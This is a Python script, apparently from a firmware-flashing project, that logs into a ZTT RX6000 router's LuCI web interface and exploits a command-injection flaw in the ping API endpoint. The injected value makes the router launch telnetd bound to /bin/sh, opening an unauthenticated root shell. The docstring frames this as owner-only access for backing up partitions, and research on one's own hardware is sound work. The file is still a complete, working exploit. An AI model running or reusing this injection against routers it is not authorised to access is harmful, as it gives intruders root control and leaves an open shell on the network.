"""Enable root telnet on stock ZTT RX6000 firmware via authenticated LuCI.

The stock `/api/ZRnetwork/ping` endpoint passes its `url` parameter to a shell
without sanitisation. This tool uses that ONLY on the device you own, to get a
local root shell so partitions can be backed up before flashing.

Usage:
    python scripts/probe.py --user user --password '<label password>'
    ROUTER_PASSWORD='<label password>' python scripts/probe.py
"""
import argparse
import http.client
import os
import re
import sys
import time
import urllib.parse

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import common


def login(host, user, password):
    c = http.client.HTTPConnection(host, 80, timeout=10)
    body = urllib.parse.urlencode({"luci_username": user, "luci_password": password})
    c.request("POST", "/cgi-bin/luci", body=body,
              headers={"Content-Type": "application/x-www-form-urlencoded",
                       "User-Agent": "Mozilla/5.0"})
    r = c.getresponse()
    r.read()
    cookie = ""
    for k, v in r.getheaders():
        if k.lower() == "set-cookie":
            cookie = v.split(";")[0]
    loc = r.getheader("Location", "")
    c.close()
    if r.status not in (200, 302) or not cookie:
        raise RuntimeError("login failed: status=%s location=%s" % (r.status, loc))
    m = re.search(r";stok=([0-9a-f]+)", loc)
    stok = m.group(1) if m else ""
    if not stok:
        c = http.client.HTTPConnection(host, 80, timeout=10)
        c.request("GET", "/cgi-bin/luci", headers={"Cookie": cookie})
        r2 = c.getresponse()
        page = r2.read().decode("utf-8", "replace")
        c.close()
        m = re.search(r";stok=([0-9a-f]+)", page)
        stok = m.group(1) if m else ""
    if not stok:
        raise RuntimeError("could not extract stok from response")
    return cookie, stok


def inject(host, cookie, stok, payload):
    path = "/cgi-bin/luci/;stok=%s/api/ZRnetwork/ping?%s" % (
        stok, urllib.parse.urlencode({"url": payload}))
    c = http.client.HTTPConnection(host, 80, timeout=20)
    c.request("GET", path, headers={"Cookie": cookie, "User-Agent": "Mozilla/5.0"})
    r = c.getresponse()
    out = r.read().decode("utf-8", "replace")
    c.close()
    return r.status, out


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default=common.ROUTER_IP)
    ap.add_argument("--user", default=os.environ.get("ROUTER_USER", "user"))
    ap.add_argument("--password", default=os.environ.get("ROUTER_PASSWORD", ""))
    ap.add_argument("--port", type=int, default=common.ROUTER_TELNET_PORT)
    args = ap.parse_args()
    if not args.password:
        ap.error("pass --password or set ROUTER_PASSWORD (read from device label)")

    cookie, stok = login(args.host, args.user, args.password)
    print("LOGIN OK (cookie=%s, stok=%s)" % (cookie.split("=")[0], stok[:8] + "..."))

    payload = "$(/usr/sbin/telnetd -l /bin/sh -p %d >/tmp/telnetd.log 2>&1 &)" % args.port
    status, out = inject(args.host, cookie, stok, payload)
    print("INJECT status=%s response=%s" % (status, out.strip()[:200]))

    for i in range(20):
        try:
            s = common.connect(args.host, args.port, timeout=1.0)
            s.close()
            print("ROOT TELNET READY on %s:%d (t+%ds)" % (args.host, args.port, i + 1))
            return
        except Exception:
            time.sleep(1)
    raise SystemExit("telnet did not open; check stock firmware version and label password")


if __name__ == "__main__":
    main()
